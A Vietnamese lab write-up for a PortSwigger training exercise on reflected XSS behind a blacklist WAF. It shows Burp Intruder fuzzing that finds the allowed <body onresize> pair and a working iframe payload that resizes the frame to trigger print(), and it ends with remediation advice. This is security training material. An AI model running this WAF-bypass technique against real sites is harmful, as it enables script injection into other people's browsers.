# Lab: Reflected XSS into HTML context with most tags and attributes blocked

## Objective
Khai thác thành công lỗ hổng Reflected XSS trong môi trường có Tường lửa ứng dụng web (WAF) bảo vệ nghiêm ngặt. Sử dụng kỹ thuật Fuzzing danh sách đen bằng Burp Intruder để tìm ra cặp thẻ và sự kiện hợp lệ (`<body>` và `onresize`), sau đó xây dựng trang web mồi bẫy trên Exploit Server kết hợp thẻ `<iframe>` tự co dãn để kích hoạt tự động hàm `print()`.

---

## Approach

Quá trình điều tra và khai thác được triển khai qua 4 giai đoạn chuẩn của một Chuyên gia kiểm thử xâm nhập:

### Giai đoạn 1: Thăm dò bề mặt & Nhận diện Tường lửa WAF
- Nhập thử một payload XSS cơ bản vào thanh tìm kiếm:
  `GET /?search=<script>alert(1)</script> HTTP/2`
- Phản hồi từ máy chủ:
  ```html
  <pre>"Tag is not allowed"</pre>
  ```
  HTTP Status Code: `400 Bad Request`.
- **Kết luận bước đầu**: Ứng dụng triển khai Tường lửa ứng dụng web (WAF) dựa trên cơ chế Danh sách đen (Blacklist). Bất kỳ thẻ HTML nguy hiểm nào trong danh sách đều bị chặn ngay lập tức.

---

### Giai đoạn 2: Liệt kê thẻ HTML hợp lệ qua Burp Intruder (Tag Enumeration)
- Đưa yêu cầu tìm kiếm vào **Burp Intruder** (`Ctrl + I`).
- Cấu hình vị trí đặt biến (Positions):
  ```http
  GET /?search=<§§> HTTP/2
  ```
- Nạp toàn bộ danh sách thẻ HTML chuẩn từ PortSwigger XSS Cheat Sheet vào tab **Payloads**.
- **Kinh nghiệm gỡ lỗi thực tế (Debugging Note)**:
  - Khi thiết lập vị trí bắn, phải bấm `Clear §` trước để xóa sạch các dấu `§` mặc định trong Cookie và Header. Nếu để sót, Burp sẽ tự động tạo thêm cột `Position: 2`, dẫn đến việc các thẻ bị bắn vào Header thay vì tham số `search`, gây ra kết quả dương tính giả (False Positive) với hàng loạt mã 200.
- **Kết quả sau khi quét chuẩn**:
  - Hầu hết các thẻ nguy hiểm (`<script>`, `<img>`, `<svg>`, `<iframe>`) đều bị trả về mã `400`.
  - Duy nhất một thẻ có khả năng chứa mã thực thi được cấp phép là thẻ **`<body>`** (HTTP `200 OK`).

---

### Giai đoạn 3: Liệt kê thuộc tính sự kiện qua Burp Intruder (Attribute Enumeration)
- Giữ cố định thẻ `<body>` và tiến hành kiểm tra danh sách sự kiện:
  ```http
  GET /?search=<body%20§x§=1> HTTP/2
  ```
  - `%20`: Mã hóa URL của khoảng trắng để phân tách tên thẻ và thuộc tính.
  - `§x§`: Tọa độ nạp danh sách sự kiện (chỉ bôi đen duy nhất chữ `x`).
  - `=1`: Giá trị giả lập (Dummy value) để hoàn thiện cú pháp thuộc tính `name=value`, bắt buộc WAF phải kích hoạt biểu thức chính quy (Regex) kiểm tra.
- Nạp danh sách 145 sự kiện JavaScript từ Cheat Sheet vào tab **Payloads** và bấm `Start attack`.
- **Kết quả**:
  - Hàng loạt sự kiện thông dụng (`onload`, `onerror`, `onclick`, `onmouseover`) đều bị chặn với mã `400 "Attribute is not allowed"`.
  - **Duy nhất sự kiện `onresize` được máy chủ cho phép đi qua với mã trạng thái `200 OK`!**

---

### Giai đoạn 4: Vượt rào cản tương tác người dùng bằng Exploit Server & Iframe
- **Thách thức kỹ thuật**:
  - Sự kiện `onresize` chỉ hoạt động khi kích thước khung nhìn bị co lại hoặc dãn ra.
  - Người dùng truy cập trực tiếp vào đường link `/?search=<body onresize=print()>` sẽ không tự dùng chuột kéo co dãn cửa sổ trình duyệt, khiến mã độc nằm im bất động.
  - Trình duyệt hiện đại cấm các trang web tự ý thay đổi kích thước toàn bộ cửa sổ trình duyệt của người dùng (`window.resizeTo`).
- **Giải pháp bẫy trung gian (Exploit Server)**:
  - Sử dụng Exploit Server (máy chủ của kẻ tấn công) để nhúng trang web mục tiêu vào một thẻ `<iframe>`.
  - Trên trang của Exploit Server, ta có toàn quyền kiểm soát mã nguồn. Ta dùng sự kiện `onload` của chính `<iframe>` để tự động thu nhỏ chiều rộng của nó: `this.style.width='100px'`.
  - Cú co dãn kích thước đột ngột này sẽ ép sự kiện `onresize` bên trong trang mục tiêu phải kích hoạt và gọi hàm `print()`.

---

## Đối chiếu Chuyên sâu 2 Cách Khai thác & Khám phá Bước ngoặt về Mã nguồn

Trong quá trình thực chiến, ta có 2 cách viết payload đặt vào ô **Body** của Exploit Server. Cả hai cách đều giải quyết thành công bài lab, nhưng việc "đục sâu vào mã nguồn" (Code Audit) đã hé lộ một sự thật cực kỳ thú vị:

```html
<!-- CÁCH 1: THEO ĐÁP ÁN MẪU CỦA PORTSWIGGER (CÓ %22%3E) -->
<iframe src="https://0a570001035acd34806a03ec0075009f.web-security-academy.net/?search=anhdung%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'></iframe>

<!-- CÁCH 2: PHIÊN BẢN TỐI ƯU CỦA PENTESTER (BỎ HOÀN TOÀN %22%3E) -->
<iframe src="https://0a570001035acd34806a03ec0075009f.web-security-academy.net/?search=anhdung%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'></iframe>
```

### 🔬 Phát hiện Bước ngoặt khi Soi Cây DOM (The DOM Discovery):
- Ban đầu, theo lý thuyết thông thường về ô tìm kiếm, nhiều người nghĩ rằng từ khóa tìm kiếm sẽ rơi vào thuộc tính `value` của thẻ `<input>` (`<input value="...">`), do đó cần dùng `">` (`%22%3E`) để đóng `value` và đóng thẻ `<input>`.
- **Tuy nhiên, khi soi trực tiếp vào mã nguồn HTML thực tế của bài lab bằng DevTools**:
  ```html
  <input type=text placeholder='Search the blog...' name=search>
  ```
  $\longrightarrow$ **Thẻ `<input>` trong bài lab này là HTML tĩnh, HOÀN TOÀN KHÔNG CÓ THUỘC TÍNH `value`!**
- Dữ liệu người dùng tìm kiếm **CHỈ DUY NHẤT phản xạ vào giữa cặp thẻ tiêu đề**:
  ```html
  <h1>0 search results for '[DỮ_LIỆU_CỦA_BẠN]'</h1>
  ```

### 📊 So sánh Cơ chế Phân tích cú pháp của Trình duyệt giữa 2 Cách:

#### 1. Ở Cách 1 (Dùng `anhdung%22%3E%3Cbody...`):
- Máy chủ giải mã và in vào thẻ `<h1>`:
  ```html
  <h1>0 search results for 'anhdung"><body onresize=print()>'</h1>
  ```
- Trình duyệt đang ở chế độ đọc văn bản thuần (Text Node) của thẻ `<h1>`. Nó thấy ký tự `"` và `>` $\longrightarrow$ **Nó coi `"` và `>` chỉ là 2 ký tự chữ bình thường hiển thị lên màn hình**!
- Ngay sau đó, nó gặp thẻ `<body onresize=print()>` $\longrightarrow$ Kích hoạt sự kiện toàn trang $\longrightarrow$ **Bài lab vẫn Solved!**
- **Kết luận**: Ký tự `">` (`%22%3E`) ở Cách 1 là **HOÀN TOÀN DƯ THỪA**, nó chỉ là tàn dư thói quen "bắn đón đầu" (Polyglot habit) của tác giả PortSwigger!

#### 2. Ở Cách 2 (Dùng `anhdung%3Cbody...`):
- Máy chủ giải mã và in vào thẻ `<h1>`:
  ```html
  <h1>0 search results for 'anhdung<body onresize=print()>'</h1>
  ```
- Mã nguồn cực kỳ sạch sẽ, không có ký tự rác.
- Trình duyệt gặp trực tiếp thẻ `<body onresize=print()>` $\longrightarrow$ Kích hoạt sự kiện toàn trang $\longrightarrow$ **Bài lab Solved 100%!**
- **Kết luận**: Đây là cách tiếp cận chuẩn mực nhất, phản ánh chính xác người làm lab đã thực sự hiểu rõ cấu trúc DOM của trang web mục tiêu!

---

## Step-by-Step Solution

1. Truy cập vào trang web bài lab và bấm nút **Go to exploit server** trên thanh điều hướng.
2. Tại ô **Body** của Exploit Server, nhập đoạn mã bẫy tối ưu:
   ```html
   <iframe src="https://0a570001035acd34806a03ec0075009f.web-security-academy.net/?search=anhdung%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'></iframe>
   ```
3. Bấm nút **Store** để lưu trữ trang bẫy lên máy chủ của kẻ tấn công.
4. Bấm nút **View exploit** để kiểm tra thực tế:
   - Trình duyệt mở trang `/exploit`. Khung `<iframe>` tải trang web mục tiêu, sau đó tự động co nhỏ chiều rộng xuống `100px`.
   - Hộp thoại in ấn `print()` lập tức bật lên trên màn hình mà không cần bất kỳ thao tác kéo chuột nào.
5. Bấm nút **Deliver exploit to victim** để mô phỏng việc gửi đường link bẫy này cho nạn nhân (Victim Bot của PortSwigger).
6. Quay lại tab chính của bài lab, thông báo xuất hiện:
   **"Congratulations, you solved the lab!"**.

---

## Deep Dive: Mổ xẻ cơ chế phân tích cú pháp (Parser Mechanics)

### 1. Hiện tượng gộp thẻ của trình duyệt (HTML5 Body Merging)
- Khi thẻ `<body onresize=print()>` xuất hiện bên trong thẻ `<h1>`:
  Theo đặc tả HTML5 Tree Construction: Một trang web chỉ được phép có duy nhất 1 thẻ `<body>`. Khi phát hiện thẻ `<body>` phụ xuất hiện trong cây DOM, trình duyệt **tự động gộp thuộc tính `onresize=print()` vào thẻ `<body>` chính của toàn bộ trang web** (`window.onresize = print`).

### 2. Ngòi nổ tự động co dãn (Iframe Resize Trigger)
- Thuộc tính `onload=this.style.width='100px'` được gắn trực tiếp trên thẻ `<iframe>`.
- Ngay khi tài liệu bên trong khung tải xong, mã JavaScript của kẻ tấn công bóp nghẹt khung nhúng từ độ rộng ban đầu xuống còn 100px.
- Khung nhìn (Viewport) của trang mục tiêu bên trong bị thay đổi kích thước $\rightarrow$ Sự kiện `onresize` lập tức bùng nổ!

---

## Remediation (Biện pháp phòng thủ đúng đắn)

1. **Từ bỏ cơ chế lọc danh sách đen (Blacklist Failure)**:
   - Bài lab này chứng minh tính vô dụng của việc chặn danh sách đen: Dù đã chặn hàng trăm thẻ và sự kiện, chỉ cần bỏ quên duy nhất 1 cặp (`<body>` và `onresize`) là toàn bộ hệ thống sụp đổ.
2. **Áp dụng mã hóa ngữ cảnh (Context-Aware HTML Entity Encoding)**:
   - Khi in dữ liệu vào thân HTML (`<h1>`), bắt buộc phải mã hóa các ký tự điều khiển:
     - `<` chuyển thành `&lt;`
     - `>` chuyển thành `&gt;`
3. **Chống nhúng khung lừa đảo (Anti-Framing Defense)**:
   - Triển khai tiêu đề bảo mật HTTP để cấm các trang web khác tự ý nhúng trang web của mình vào `<iframe>`:
     ```http
     Content-Security-Policy: frame-ancestors 'none';
     X-Frame-Options: DENY
     ```
   - Khi có tiêu đề này, thẻ `<iframe>` trên Exploit Server sẽ bị trình duyệt chặn không cho tải, triệt tiêu hoàn toàn vector tấn công co dãn màn hình!
